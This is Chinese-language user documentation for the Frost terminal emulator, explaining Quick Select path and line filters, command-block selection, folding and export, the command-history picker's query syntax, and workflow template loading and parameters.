可用英文双引号、中文双引号、`「」` 或 `『』`，多个条件用空格隔开。
引号内只匹配待复制的内容。引号未闭合或内容为空时，界面会显示 `Invalid phrase` 并暂停复制。

用 `后缀：rs、md` 或 `ext:rs,md` 按路径和网址中的文件名筛选，支持 `.rs` 和 `tar.gz` 等写法。
输入 `类型：路径 ext:rs -后缀：test.rs` 可排除以 `.test.rs` 结尾的文件。
筛选忽略行列号、网址参数和片段，复制仍保留原文。`.env` 这类只有前导点的文件名没有后缀。
可用 `扩展名` 代替 `后缀`。后缀列表留空、多写逗号或使用 `*.rs` 等通配符时会暂停复制。

如果编译器输出 `Program.cs(8,3): error`，可用 `文件名：Program.cs` 或 `后缀：cs`
筛选，复制结果会保留行列号 `Program.cs(8,3)`。同目录的裸文件名需要在位置后带冒号，
以免选中普通函数调用。也支持 `C:/src/Main.cpp(42)` 和 `\\server\share\Main.cpp`。
含空格的 Windows 绝对路径可在诊断行开头直接识别，例如
`C:\My Project\Main.cpp(42): error`。在其他位置请用引号括住完整路径。

报错路径中的空格会保留。例如，对于 `File "/work/我的项目/main.py", line 14`，
输入 `ext:py line:14` 可复制 `/work/我的项目/main.py:14`。对于
`at parse (/work/a b.ts:14:2)`，输入 `行号：14 列号：2` 可复制 `/work/a b.ts:14:2`。
也支持 Rust 的源码箭头、Java 和 Go 调用栈、.NET 源文件行号，以及带引号的编译器路径。
用 `name:` 筛选文件名时，按键表情 `*️⃣` 按原文匹配，普通星号 `*` 才是通配符。

对于 `src/lib.rs:8:2:let value = 1;` 这样的搜索结果，快速选择会提取
`src/lib.rs:8:2`，并继续扫描后面的内容。也支持 `rg -n` 不带列号的输出。
位置须在行首，路径需带目录和扩展名，且不加引号。
例如，`net/config.ini:16:192.0.2.7:8080` 可分别用 `line:16` 选中文件位置、用
`type:address` 选中地址和端口。

用 `行号：8` 或 `line:8` 可找到 `src/lib.rs:8:2`、`Program.cs(8,3)`，
以及覆盖第 8 行的文件链接，如 `README.md#L7-L12` 或 GitLab 链接中的 `#L7-12`。
输入 `后缀：rs 行号：7、12-20 -行号：15`，可筛出第 7 行或与第 12 至 20 行有交集的
Rust 文件位置，同时排除覆盖第 15 行的结果。行号须为正整数，列号、端口和网址参数不参与匹配。
区间未写完或起止颠倒时会暂停复制。

用 `line:8 col:3` 或 `行号：8 列号：3` 同时定位行和列，例如 `src/lib.rs:8:3`、`Program.cs(8,3)`。
`col:` 也可写作 `column:`，支持列表、区间和排除，例如 `列号：2、5-9 -col:6`。
只有明确标出列号的位置才会命中正向列号筛选。复制时保留原文。

需要把结果交给脚本时，按 `Shift+Enter` 或点击 **JSON**，按上述范围复制为
JSON 字符串数组。即使只有一项，复制内容也会保留方括号，
例如 `["./src/main.rs:7:2"]`。没有可复制的项或筛选条件有误时不会改写剪贴板。

需要程序直接读取行列号时，按 `Ctrl+Alt+Shift+Enter` 或点击 **Locations**。
每个路径候选项对应一个 JSON 对象，保留同一个文件的不同位置，按原列表顺序输出。网址、地址等非路径结果会跳过。没有路径时剪贴板保持原样。

```json
[
  {"value":"src/lib.rs:8:4","path":"src/lib.rs","line":8,"column":4,"end_line":null},
  {"value":"docs/用户 手册.md#L4-L7","path":"docs/用户 手册.md","line":4,"column":null,"end_line":7}
]
```

`value` 为完整原文，`path` 只去掉识别出的有效位置，保留大小写、空格和相对路径前缀。
`line` 和 `column` 分别为起始行号和列号，`end_line` 只在显式范围里填写。未提供的坐标为 `null`。
此操作不读取磁盘上的文件。

只需要文件清单时，按 `Ctrl+Shift+Enter` 或点击 **Paths**。
它只复制上述范围中的路径，去掉可识别的行列号，按首次出现顺序去重，每行一条。
例如，`src/main.rs:7:2` 和 `src/main.rs#L9-L12` 合并为一条 `src/main.rs`。
路径保留原有大小写、空格和相对路径前缀，不做 Shell 转义。只有网址等非路径结果时，剪贴板保持不变。
要保留位置或同时复制网址，可用 `Ctrl+Enter`。
在 Quick Select 内按 `Alt+D` 或选择 **Dirs**，复制当前范围中的去重父目录。仅包含显式父目录，保持原始路径、盘符和共享根目录。已绑定 `Alt+D` 时可用按钮。

只需要文件名时，按 `Alt+N` 或点击 **Names**。Frost 去掉目录和位置后再去重，
例如 `src/main.rs:7:2` 和 `tests/main.rs#L9` 只复制一行 `main.rs`。
它优先使用全部勾选项，包含当前筛选隐藏的项。未勾选时使用所有匹配项。
如果已给 `Alt+N` 绑定其他命令，仍可使用按钮。

用 `has:space` 或 `有：空格` 找出含空格的路径，用 `has:absolute` 或 `有：绝对路径` 匹配以 `/` 开头的路径、带根目录的 Windows 盘符路径和 UNC 路径。它们只检查提取到的拼写，不展开 `~`，也不访问文件。条件可组合或用减号排除。例如 `has:absolute has:space ext:rs` 只看绝对路径中带空格的 Rust 文件。

要拿这些路径当作 POSIX Shell 命令的参数，按 `Alt+A`、`Ctrl+Alt+Enter` 或点击 **Args**。已有 `Alt+A` 绑定时仍可使用按钮。
范围和去重规则与 **Paths** 相同。每个路径单独用单引号引用，再用空格连接，保留空格、美元符号和单引号等字符。
例如终端中的 `src/app.rs:4 "src/My File.rs:7:2"` 会复制为 `'src/app.rs' 'src/My File.rs'`。
路径以 `-` 开头时，若命令支持，请先在命令后加 `--`，再粘贴参数。引用格式适用于 Bash、sh 等 POSIX Shell。
此操作只写入剪贴板，不会回填或执行命令。

筛选词之间也可用全角空格。粘贴超长或含换行的条件时会暂停复制，`F5` 刷新后仍须先修改查询。

输入 `文件名：main.rs` 或 `name:main.rs` 匹配完整文件名，忽略大小写。
例如，它能找到 `src/Main.RS:7:2`，也会保留复制内容中的行列号。
用 `*` 匹配任意长度的文字，包括空串。用 `后缀：rs -文件名：*.test.*` 排除测试文件，
用 `文件名：“年度 报告*.pdf”` 查找带空格的名称。文件名条件留空、引号不配对、
使用路径分隔符或 `?` 时会暂停复制。要搜索字面量 `name:main.rs`，请输入 `“name:main.rs”`。

命令面板和 Quick Select 会根据当前列表的可见高度和实际换行位置处理 `Page Up`、`Page Down`。窗口或字号变化后，下一次布局会重新计算翻页距离。

在 Quick Select 中用 `has:line` 查找带有效行号的位置，`has:column` 进一步要求列号，`has:parent` 只保留有明确父目录的文件路径。可用 `tree:src has:line -has:column` 提取源码树中只有行号的记录，也可写成 `目录树：src 有：行号 -有：列号`。网址的端口不算行号，查询词本身可用双引号包住进行字面匹配。

Quick Select 支持按完整目录筛选。用 `parent:src` 只看直接位于 `src` 的文件，用 `tree:src -tree:src/build ext:rs` 检索整棵子树并排除构建目录。也可输入 `目录树：“项目 甲” -父目录：“项目 甲”` 只看下级目录。匹配忽略大小写，保留 `src`、`./src`、`/src` 的区别，不访问磁盘，不改写复制内容。

多个目录下有同名文件时，用 `dir:src name:main.rs -dir:generated` 查找位于 `src` 下且不在 `generated` 下的 `main.rs`。
目录按完整名称匹配，忽略大小写，`src` 不会匹配 `src-old`。可连写相邻目录，如 `dir:ui/src`，
或用引号保留空格，如 `目录：“My Project\src”`。文件名、网址主机名和查询参数都不参与目录匹配。

用 `glob:` 或 `通配：` 按完整路径筛选，忽略大小写。每一段中的 `*` 匹配零个或多个字符，
`?` 匹配一个字符。单独一段 `**` 可跨越零层或多层目录。支持 `/` 和 `\` 分隔符。

- `glob:src/*.rs` 匹配 `src/main.rs:7:2`、`./src/main.rs` 和网址中的 `/src/main.rs`。子目录下的文件可用 `glob:src/**/*.rs` 查找。
- `glob:**/src/**/*.rs -glob:**/generated/**` 查找任意层级的 `src` 目录中的 Rust 文件，排除 `generated` 目录。可继续加 `line:8` 限定行号。
- `通配：“C:\My Files\src\??.rs”` 可匹配 `C:\My Files\src\入口.rs(42,2)`。

网址的主机、参数和片段以及文件行列号不参与通配匹配，普通复制仍保留原文。
空路径段、嵌在名称中的 `**` 或过于复杂的模式会暂停复制。简化条件后可以重试。

相邻的 Markdown 链接会分开列出。例如，屏幕上出现 `[源码](./src/示例 1.rs#L2-L5)` 时，
输入 `type:path 示例`，选中该项后按 `Enter`，即可复制完整的 `./src/示例 1.rs#L2-L5`。
筛选只在本机进行，输入 `?` 也不会请求 AI。复制不会打开链接、回填或执行命令。

打开后列表保持不变。按 `F5` 刷新当前窗格，沿用筛选条件并选中首个匹配项。
刷新时会清空旧结果，无法读取时可按 `F5` 重试。优先读取终端网格，还可包含最近 32 条已完成命令的
输出。备用屏幕只读取自身网格。每次最多扫描 128 KiB，列出 128 个不同结果，
跳过超过 2,048 字节的单项。出现 **Limited snapshot** 也可能是因为存在截断行或
隐藏文字。链接按屏幕上的文字匹配，复制时不会用隐藏的 OSC 8 目标替换标签。
可在 `keybindings.toml` 中给 `edit:quick_select` 绑定其他按键。

Block mode 的命令首行支持普通单击；`Shift+单击` 可从卡片任意行选择连续范围，
`Ctrl+Shift+单击` 可从任意行切换单块。正文普通/双击/三击仍归终端原生文本选择，
`Ctrl+单击` 链接仍打开链接。右键卡片任意位置会在指针旁打开固定 pane/块目标的动作面板，
可复制、向 Agent 附加该块、回填、书签、跳转、搜索和导出；失败块额外提供
**Fix with Agent** / **Explain with Agent** / **Retry**；右键已选范围中的块不会折叠范围。
有精确保留输出的已完成块还提供 `Collapse output / Expand output`：折叠会从滚动文档中真正
移除输出行并放入一行可点击摘要，不修改 PTY 原始缓冲；块级复制、导出与 Agent 仍使用完整输出。
`Ctrl+Alt+Z` 与命令面板的 **Collapse or Expand Block Output** 是同一动作的键盘入口，但只作用于
**当前选中块**：右键菜单有指针指向的目标，快捷键没有，因此不会像复制类动作那样回退到"最新块"
去折叠你正在阅读的输出；无选区或该块输出已被淘汰时只提示，不做任何折叠。
折叠期间的文本选区会跨投影重建保留：命令输出继续打印时高亮不再被清空——每个端点记住自己
所在的稳定原始单元格，重建后重新定位（滚动位置本来就是这样跨同一次重建保持的）。在任何
可能让选区悄悄改变含义的情况下则一律安全丢弃（与旧行为一致）：列选择（Alt+拖动，因为
端点之间的行会被重新排布）、宽度变化（历史会重新折行）、以及有效折叠集合发生变化（刚露出
的行会落进用户从未拖过的范围）。被折叠的输出在整个过程中始终不可复制。
Block Mode 关闭或进入 alternate screen 时会暂时绕过折叠视图，返回后恢复原状态。
书签以琥珀标记同时显示在 gutter 与滚动条上，块被历史保留策略淘汰或执行
“清空已完成块”时自动移除。清空会统一经过确认框，明确当前 pane 将移除的块数，
并清除这些块的书签和选区，但保留当前提示符或正在运行的命令。**Undo Clear Blocks**
可恢复最近一次实际清除的块及仍在预算内的内容；仅保留一层快照，恢复不带回书签或选区。
再次清空一个已空的 pane 不会覆盖这份快照。该操作不删除持久化命令历史索引。
无选区时 `Ctrl+↑` 从最新块开始选择；已有选区后普通 `↑/↓`
折叠到相邻块，`Shift+↑/↓` 扩缩连续范围（这三组键与 `Ctrl+Alt+Z` 一并列在帮助面板里）。
多块范围的活动边已经位于最新块时，Frost 的防误触策略是第一次普通 `↓` 只把范围收拢到
该最新块，第二次才退出选块状态并给出提示；一个误触不会直接清空整段选择。
选区存在且提示符空闲时，`Enter` 与 `Ctrl+Shift+I` 都先打开所选命令的只读审阅，
按终端顺序展示批次预览（超长内容会明确标注截断）；审阅内的 Enter 不会回填，
必须显式点击 **Insert into prompt · not run**。Copy/Insert 始终校验整个选区，不仅是可见预览。
`Ctrl+Shift+I` 也可检查暂时不能安全回填的选区，Copy/Insert 分别按各自的安全条件启用或禁用。
若提示符已有输入等原因不能进入 Enter 召回路径，Enter 仍按原样提交你输入的那一行，
并说明选区为何未被回填；命令运行中 Enter 仍原样交给前台程序。
确认 Insert 后，多命令只在 shell 开启 bracketed paste 时作为可编辑多行文本保留；
否则只回填第一个逻辑行，后续换行不会触发执行。
`Ctrl+,` / `Ctrl+.` 会循环跳到上一个/下一个书签；已有块选区时
`Ctrl+Shift+↑/↓` 定位到活动块顶部/底部，无选区时仍保留原提示符导航快捷键。

块搜索的 `All / Cmd / Out` 范围可限制全部文本、仅命令或仅输出，`Ctrl+O` 循环切换。
范围过滤在 500 条命中上限之前完成，不会被另一类文本挤占结果预算。
[命令块浏览器](#命令块浏览器) 的分类按钮可与查询条件组合使用，留空搜索文字即可浏览筛选结果。
每条结果都有独立、完整标注的 `☆ Bookmark` / `★ Remove` 操作。点击只更新该块的
书签，不会定位或关闭面板，同一块的重复命中会立即同步。`Ctrl+Shift+B` 明确作用于当前高亮结果，
并按一次物理 B 最多切换一次；刷新中或结果已淘汰时安全拒绝且在面板内说明原因。Bookmarked 为空时
会先指引切回 **All**、搜索一个块再添加书签，不再建议对不存在的选中行使用快捷键；已有书签但
当前 scope 没有可索引文本时，即使 query 非空也会准确说明缺少该 scope 文本，而非笼统报无匹配。
面板完全可键盘操作：`Tab` / `Shift+Tab` 循环筛选视图，`Ctrl+I` 切换大小写
敏感，`Ctrl+R` 切换 Rust 正则（与查找栏同一套约定），`↑/↓` 循环选择，`Ctrl+↑/↓` 按命令块跳转，
`Ctrl+Home/End` 跳到首尾，`PageUp/PageDown` 每次移动十条，`Enter` 定位，`Esc` 关闭。
点击筛选按钮或 `Aa` / `.*` 后焦点会立即交还查询框，不会让输入框静默失焦。`Shift+Enter`
就地跳到下一个命中而**不关闭面板**，因此顺着一条查询逐个查看结果不必反复重开面板重打查询；
只有目标仍存在且实际完成定位后才会关闭或前进；刚被淘汰的结果会刷新列表、保持面板并给出提示。
关闭后再打开会在当前窗口进程内恢复上次有效查询、匹配选项、范围和元数据视图，但不会写入配置
或会话快照；`Ctrl+U` 只清空查询，**Reset** 或 `Ctrl+Shift+U` 会把查询、匹配选项、范围及
元数据视图一次恢复默认，超过 4 KiB 的无效文本不会被记住。鼠标点击这些控件后仍会自动回焦查询框。

新命令完成或旧块被淘汰时，浏览器会自动刷新。刷新期间旧结果变暗，计数行显示
`Previous results · updating…`，暂时不能定位、复制或修改书签。刷新后会尽量保留原来的选中项。
如果它已被淘汰，则选中最接近原位置的结果。更改查询或筛选条件后会从第一项开始。

点击 **Refresh** 或单独按 `F5` 可手动刷新。长按只触发一次，带修饰键的 `F5` 不刷新。
若自定义的 `block:search` 快捷键与刷新键重合，优先切换面板。长按打开面板的快捷键不会立即关闭面板。
后台正在构建索引时，多次刷新请求最多合并为一次后续构建。查询有误时会显示错误并暂停手动刷新。

结果行显示块状态与耗时，计数行显示当前位置（如 `3 of 17 matches`）。当前窗格没有命令块时，
面板会提示需要 OSC 133 集成。结果列表一次最多渲染 48 行，滚轮和拖动可在这部分结果内滚动，
键盘上下键可遍历全部命中。长行因窗口宽度自动折行时，定位会跳到实际包含命中的物理行。若回滚记录已淘汰但有
捕获快照，搜索与复制仍可用，定位会安全降级到逻辑行首或块首。Block Mode 关闭、命令运行中
或全屏程序占用 alternate screen 时，物理 Block 快捷键会透传给前台程序，不会只弹
提示后吞键；命令面板和右键菜单仍是明确的鼠标操作入口。

面板与提示的一致性：任何带输入框的浮层（块搜索、命令面板、历史选择器、查找栏等）都只需
**一次 `Esc`** 关闭——焦点输入框吞掉的那次 `Esc` 会被重新投递给浮层本身，且仅在确有浮层
持有 `Esc` 时才投递，绝不会变成发给前台程序的多余 ESC 字节。`Ctrl+Shift+↑/↓` 提示符导航
不再在无 OSC 133 的 pane 上静默吞键：没有任何提示符标记时说明需要 shell 集成，有标记但已
到边界时说明"没有更早/更新的提示符"。连续相同的提示会合并刷新而不是堆叠，因此按住快捷键
不会刷屏。

搜索索引优先保留最新块：UI 线程的 source retained ceiling 为 8 MiB（计入 source Vec
与 String capacity），lowercase 在后台构建，cache retained ceiling 为 16 MiB（计入 cache
Vec、原文与折叠文本的实际 capacity）。重建前会释放旧索引，只保留最多 500 条变暗的结果预览。
惰性迭代器仍需先物化第一个被拒 source（单块输出上限约 1 MiB），
cache admission 也会短暂构造一个随后被预算拒绝的 lowercase candidate；这两项瞬时分配不属于
retained ceiling。同一 pane 同时只运行一个 cache worker；连续完成事件会合并，旧 worker
返回后先释放 stale build 再启动一次最新版本重建。索引期间可继续输入筛选条件；新命令完成、缺失 `D` 后由下一提示符
收束或产生 Background 块时会自动刷新。若预算省略了更老块，结果区会明确显示
`older blocks not indexed`，不会把部分索引伪装成完整历史。查询缓冲区（包括纯空白粘贴）
限制为 4 KiB，正则编译器另有 2 MiB 上限；大小写折叠扩展（如 `İ` → `i` + combining dot）
会映回原文 Unicode scalar span，不会把缓存坐标误用于跳转。

完成来源与退出结果独立记录：匹配的 OSC 133 `C`/`D` 是 healthy；若 `D` 丢失，下一
提示符只会将块标为 `inferred`，不会虚构退出码、耗时或完成时间。畸形或 id 不匹配的
`D`，以及保留窗口内近期错序/重复的 id，不会关闭当前命令。推断事件可以解除本地严格
关联的 Agent 等待，但不会进入桌面完成通知、执行日志或持久化命令历史；未知退出码也绝不会
按 0 写成成功。卡片 badge 与
右键面板会提示退化生命周期，Markdown/JSON 导出则明确携带 completion provenance 与
lifecycle health；Background 输出不计入命令生命周期健康汇总。

命令文本捕获有 16 KiB 上限；超过上限时保留 UTF-8 安全前缀并明确标为截断，复制与
导出仍可使用，但 Recall/Reinput、Agent 和持久化历史不会把不完整命令当成可执行文本。
若 OSC 133 已进入命令生命周期却无法恢复命令内容，会显示不可用占位而不会误归类为
Background。

命令面板中的 **Export Session Blocks as Markdown/JSON** 会把当前 pane 仍保留的
已定型块（最多 256 条，也包括缺失结束标记后由下一提示符收束的记录）写入
`$XDG_DATA_HOME/frost/exports/`（通常是 `~/.local/share/frost/exports/`）。JSON 和
Markdown 都会明确标记命令截断、输出已淘汰及完成来源；JSON 继续保留兼容的
`completion_observed`，并新增 `start_mark_seen`、`completion_provenance` 与
`lifecycle_health`；文件按本地时间命名，
同秒多次导出不覆盖，先私密暂存并原子发布，目录与文件权限分别为 `0700` / `0600`。
JSON 使用版本化的 `frost.block-session` v1 envelope，记录 pane session、捕获时间、
块顺序和截断/淘汰汇总，后续字段演进不再依赖无版本裸数组。

快捷键从 `$XDG_CONFIG_HOME/frost/keybindings.toml`（通常是 `~/.config/frost/keybindings.toml`）加载，并与默认绑定合并。chord 语法与 jterm 家族共享（来自 `jterm_core`）：修饰键顺序任意，接受 `control`、`option`、`cmd`/`command`/`win`/`meta` 等修饰键别名，以及 `enter`/`return`、`esc`/`escape`、`arrowleft`/`left`、`page_up`/`pageup` 等按键别名；`ctrl++` 表示加号本身（也可写 `ctrl+plus`），`\` 可写作 `backslash`，非 ASCII 按键按 Unicode 大小写折叠匹配。

## 历史命令召回

历史查询可用 `within:24h older:1h`，或 `近：24小时 早于：1小时`，将记录限定在打开选择器前 1 至 24 小时内。时间以选择器打开时为基准，刷新和翻页保持同一基准。相同条件取交集，缺少结束时间和未来时间不会匹配；无效条件会暂停回填及复制。

按 `Alt+D` 或点击 **Copy directory**，复制选中历史记录的原始工作目录。缺少或不安全的目录不会覆盖剪贴板，私密、已分离或切换后的来源会被拒绝。复制后历史选择器保持打开。
Frost 原有的 `@age`、`Ctrl+Shift+Y` 与其他历史快捷键继续可用。

`Ctrl+Shift+H` 或命令面板的 **Command History** 打开历史选择器。输入可模糊匹配命令与目录，
空查询按最近执行顺序排列。**This directory**（`Ctrl+D`）只保留与打开浮层时的当前目录完全
相同的记录，不包括子目录或缺少目录信息的记录；当前目录不可用时按钮禁用。**All / Success /
Failed**（`Ctrl+O` 循环）按退出码筛选，0 为成功，非零为失败。

按 `F1` 或点击 **Filters** 查看示例。查询开头支持与[命令块浏览器](#命令块浏览器)相同的
`@cmd`、`@contains`、`@age`、`@tree`、`@cwd` 和 `@exit` 条件，可叠加面板上的筛选按钮。先筛选执行记录，再折叠和统计次数。

- `@tree:/work -@tree:/work/vendor -@cmd:git build` 搜索工作区中与 `build` 匹配的记录，跳过依赖目录和 Git 命令。
- `-@退出码：0` 只保留已知失败记录。用 `@-@cmd:git` 可搜索字面文本 `-@cmd:git`。
- `@命令：git @次数：>=2 status` 在同一目录至少执行两次的 `git` 命令中搜索 `status`。
- `@cmd:"cargo test" @age:<1d` 保留过去一天以 `cargo test` 开头的命令，包括带其他参数的记录。
- `@cmd:cargo @contains:--lib -@contains:--dry-run @count:>=2` 查找同一目录下重复执行过的库命令，跳过试运行。含空格的片段可写成 `@包含：“test --lib”`。
- `@tree:/work @exit:1 build` 在 `/work` 及其子目录中，查找退出码为 1 且匹配 `build` 的记录。
- `@目录树：“/my dir” @退出码：1..3 build` 使用带空格的目录名，退出码范围包含两端。
- `@cwd:/work` 只查该目录，`@cwd:unknown` 只查缺少目录的记录。
- `@@exit:1` 将 `@exit:1` 作为搜索文字。筛选条件不完整时，面板保留输入，暂停复制和回填。

点击 **24h** 或按 `Ctrl+T` 只看最近 24 小时内完成的命令。它与查询中的时间条件取交集。
`@age` 按命令结束到打开面板之间的时间筛选。打开期间基准时间固定，重新打开时更新。
命令块浏览器的 `@time` 仍表示命令本身的执行耗时。

- `@tree:/work @exit:1 @age:<24h build` 查找该项目近 24 小时内退出码为 1 的构建记录。
- `@age:1d..7d` 或 `@距今：1天..7天` 查找 1 至 7 天前完成的命令，包含两端。
- `@age:unknown` 查找缺失结束时间或结束时间晚于面板打开时刻的记录。

列表简写时间，筛选按毫秒比较。支持 `ms`、`s`、`m`、`h`、`d` 和对应的毫秒、秒、分钟、小时、天。
仅秒可以带小数，最多三位。

用 `@count:>=3` 查找同一目录下执行过至少 3 次的相同命令。次数按已加载记录计算，先应用目录、时间和退出状态等条件。
例如 `@age:<24h @exit:1 @次数：2..4 build` 查找过去 24 小时内退出码为 1 的记录中，重复 2 至 4 次且匹配 `build` 的命令。
普通列表保留每次执行及其退出码，`×3` 表示其中有 3 次符合条件。开启 **Unique** 或 **Frequent** 可按命令和目录合并。
`-@exit:0 -@count:1` 先排除成功的记录，再排除只失败过一次的命令组。
目录缺失、空字符串和纯空白记作同一组未知目录，导出的目录为 `null`。非空路径保留原有空格。
要匹配以 `@count:` 开头的命令正文，可输入 `@@count:`。

点击 **Literal** 或按 `Ctrl+F`，在命令正文中逐字查找筛选条件之后的文字，区分大小写。例如 `Target*` 会保留星号的字面含义。
匹配结果按最近执行顺序排列，可叠加目录、退出状态和去重筛选。列表高亮每条命令中首次匹配的文字。
命中位置靠后时，预览会同时显示命令开头和命中附近的文字。复制和回填仍会使用完整命令。
再按 `Ctrl+F` 可保留查询并切回模糊匹配。

点击 **Regex** 或按 `Ctrl+E`，可以用 Rust 正则匹配命令正文。默认区分大小写，`(?i)` 可忽略大小写。
例如 `@count:>=2 (?i)^cargo (build|test)$` 可以找到同一目录中各自至少执行过两次的构建或测试命令。
目录、年龄和退出码等条件写在正则前。按 `Ctrl+F` 可直接切到逐字查找，再按当前模式的快捷键恢复模糊查找。
高亮显示每条命令的首个非空命中，复制和回填仍使用完整命令。只匹配零宽位置的表达式不会选中命令。
正则编译和 DFA 缓存分别限 2 MiB，累计扫描预算为 16 MiB。表达式无效或超限时会清空结果并暂停复制和回填。
可用 `@tree` 或 `@age` 缩小范围，或改写会反复产生空匹配的表达式。

**Unique**（`Ctrl+U`）将同一命令、同一目录的重复记录折叠为最新的一次匹配执行；它在状态筛选
之后生效，因此失败视图仍会保留较早的失败，即使后来同一命令成功了。默认不启用筛选或折叠，
**Reset** 同时清空查询并恢复默认。这些操作只改变浮层展示，不修改历史文件。

在选择器里按 `Ctrl+R` 或点击 **Frequent**，可将常用命令排到前面。同一目录里的相同命令合并为一组，
按当前筛选条件下的执行次数降序排列。次数相同时沿用原来的匹配顺序。**Unique** 和 **Frequent**
都会显示重复次数（如 `×4`）和最近一次匹配执行的退出码。选择 **Failed** 后只统计失败的执行。
再次按 `Ctrl+R` 恢复原来的排序和分组设置，按 `Ctrl+U` 可直接展开所有记录。计数只包含已加载的历史。

选择器从文件末尾最多 4 MiB 读取最近最多 2,000 条完整记录。达到读取上限时会标记
**older entries not loaded**，窗口之外的记录不参与此次检索。
当命令很长或大量记录同时命中时，模糊搜索会改用计算量较小的评分方式。匹配范围保持不变，
结果的相关性排序可能变化。逐字输入和一次粘贴相同的查询会得到一致的顺序。

每页最多 15 条，列表上方显示当前范围和匹配总数。用 `PgUp` / `PgDn` 或 **Prev** / **Next** 翻页，
`Ctrl+Home` / `Ctrl+End` 跳到首条或末条。`↑` / `↓` 可跨页连续选择，到达首尾后循环。
翻页复用已加载的匹配结果，修改查询或筛选条件后回到第一页。
在命令历史、命令块浏览器和工作流列表的查询框里，`Ctrl+Home/End` 跳转列表时保留光标和选区。
单按 `Home/End` 移到查询文字的开头或末尾。

按 `Ctrl+Y` 或点击 **Copy command** 复制选中记录的完整命令。按 `Ctrl+Shift+Y` 或点击
**Copy directory** 复制执行时的目录。即使列表将主目录显示为 `~`，复制时也会保留记录中的完整路径。
若记录缺少目录信息，剪贴板内容保持不变。复制后选择器保持打开，查询和终端草稿都不会改变。

要把当前页交给脚本处理，按 `Ctrl+Alt+Y` 或点击 **Copy page JSON**（窄窗为 **Page JSON**）。
剪贴板中的 JSON 数组按当前筛选和排序列出本页最多 15 条记录。每条包括命令全文 `command`、目录 `cwd`、
退出码 `exit_code`、结束时间 `end_time_ms`（Unix 毫秒）和执行次数 `runs`。缺失的目录或时间写成 `null`。
普通列表每行代表一次执行，`runs` 为 1。**Unique** 或 **Frequent** 合并后写入该组的匹配次数。
加载中、空页、无效查询或编码后超过 1 MiB 时不会写入剪贴板。分享前请检查命令参数和路径。

按 Enter 或点击记录可将完整命令回填到原窗格供审阅，不会自动执行。按 Esc 关闭。
用于确认历史回填的 Enter 在松开前仍由界面接管，因此长按不会把重复 Enter 送入提示符执行命令。
从命令面板进入历史后点击回填，或打开命令块审阅后点击 Insert，也会接管仍按住的 Enter；主键盘与数字键盘分别跟踪松键。
保护会跨窗口失焦保留；如果系统未传来真实松键事件，可能需要额外按下并松开一次 Enter 才解除保护。
X11 下也会记录重新聚焦时已按住的主键盘或数字键盘 Enter，保护在窗口外按键后立即用鼠标回填的情况。
浮层随窗口收窄而换行筛选按钮。短窗口固定查询框，其余控件和结果一起滚动。

## Workflow 模板

workflow 是一个 TOML 或 YAML 文件：名字、可选描述与标签、一段带占位符的命令模板，
以及若干具名参数。四个 jterm 终端（anvil、ember、forge、frost）读的是同一批目录里的
同一批文件，因此从 2026-08-29 起，加载、校验与渲染由共享的 `jterm_core::workflows`
统一实现——同一个文件在哪个终端里打开都是同一个意思。

搜索路径按优先级：`~/.config/frost/workflows/` → `$FROST_WORKFLOW_DIR`（可用 `:`
分隔多个目录，只是**追加**而不替换标准位置）→ `~/.local/share/frost/workflows/` →
`XDG_DATA_DIRS` 中每个目录下的 `frost/workflows/` → 开发 checkout 的
`scripts/workflows/`。安装脚本把内置示例放进前面的 XDG data 层；源码树只是开发期兜底，
不再是已安装二进制获得示例的条件。同名 workflow 由靠前的目录胜出，因此你自己的文件可以覆盖内置示例。

按 `Ctrl+Shift+M` 打开工作流面板。每个目录最多读取 512 个工作流文件，整个库最多加载 1,024 个模板。
输入文字可在所有已加载模板的名称、描述和标签中模糊搜索。每页最多 15 条，分页时显示当前范围和匹配总数。
按 `PgUp/PgDn` 或点击 **Prev** / **Next** 翻页，修改查询后回到第一页。
`↑/↓` 可跨页循环选择，`Ctrl+Home/End` 跳到全部匹配的首条或末条，`Enter` 确认选择。

按 `F1` 或点击 **Filters** 查看示例。把筛选条件写在开头，多个条件须同时满足，
其余文字仍用于模糊搜索。标签按全名匹配，英文字母忽略大小写。

- `tag:git -tag:remote log` 只在含 `git` 且不含 `remote` 标签的模板中搜索 `log`。
- `tag:build cmd:"cargo test" -name:slow` 在构建模板中查找命令含 `cargo test` 且名称不含 `slow` 的条目。
- `name:build desc:local` 限定名称和描述。也可以写成 `名称：build 描述：local`。三个字段都按连续原文匹配，忽略 ASCII 字母大小写。
- `命令：“{{profile}}”` 搜索未展开的占位符。要把字段名作为普通查询文字，在开头加反斜杠，例如 `\cmd:git`。
- `tag:"build tools" has:required` 或 `标签：“build tools” 有：必填参数` 查找带指定标签且需要填写参数的模板。
- `tag:git arg:target` 查找声明了 `target` 参数的 Git 模板。参数名按完整拼写匹配，区分大小写。含空格时用引号括起。
- `required:container optional:tail` 匹配内置的 Docker 日志模板。也可写成 `必填：container 可选：tail`。声明了默认值的参数算作可选，空字符串也算默认值。
- `参数：target -必填：target` 只看 `target` 可选的模板。单独使用 `-必填：target` 时，未声明该参数的模板也会保留。
- `has:args -has:required` 查找所有参数都有默认值的带参模板。`-has:args` 只显示无参数模板。
- `\tag:git` 将 `tag:git` 作为搜索文字。条件不完整或冲突时，面板会提示原因并暂停选择。

列表显示前四个参数的名称和必填状态。参数筛选会检查所有声明的参数名。
只有显式使用 `cmd:` 或 `命令：` 条件时才搜索命令模板。搜索不会展开参数或读取参数默认值。
名称、描述和命令片段的累计扫描上限为 256 MiB。超限时会暂停选择，可先加标签或参数条件缩小范围，或减少片段条件。

面板先显示上次加载的模板，并在后台刷新。首次加载时可先输入查询。刷新会保留查询和输入焦点，
并按文件路径找回仍然匹配的选中模板。关闭重开不会重复启动读取，刷新失败时保留原列表并显示提示。

### 只复制工作流命令

- 无参数模板选中后，按 `F2` 或点击 **Copy**。工作流面板保持打开，原有提示符草稿不变。
- 带参数的模板先按 `F2` 或点击 **Review**，核对默认值并补全必填项。再按 `F2` 或点击 **Copy**，复制完整渲染结果。修改参数后可以再次复制。
- `F2` 已自定义时使用按钮。预览即使显示省略号，复制仍会重新渲染并验证完整命令。缺少必填值、命令为空、含不安全字符或超过 64 KiB 时不会改写剪贴板。

### workflow 参数的必填约定

预览和回填使用同一套模板规则。未填的必填参数在预览中以 `{参数名}` 标出，输入后即时更新。
预览最多显示 4 KiB，省略号只影响显示。若展开后的命令超过 64 KiB，表单会提示预览不可用，且无法回填。
点击 **Insert** 时会重新校验完整命令，回填后仍需手动执行。

- 参数声明了 `default`（包括 `default = ""`），它就有值。表单预填该默认值；你把这一行
  清空，那是一次**明确的空值**，仍然照空值渲染，不会回退到默认值。
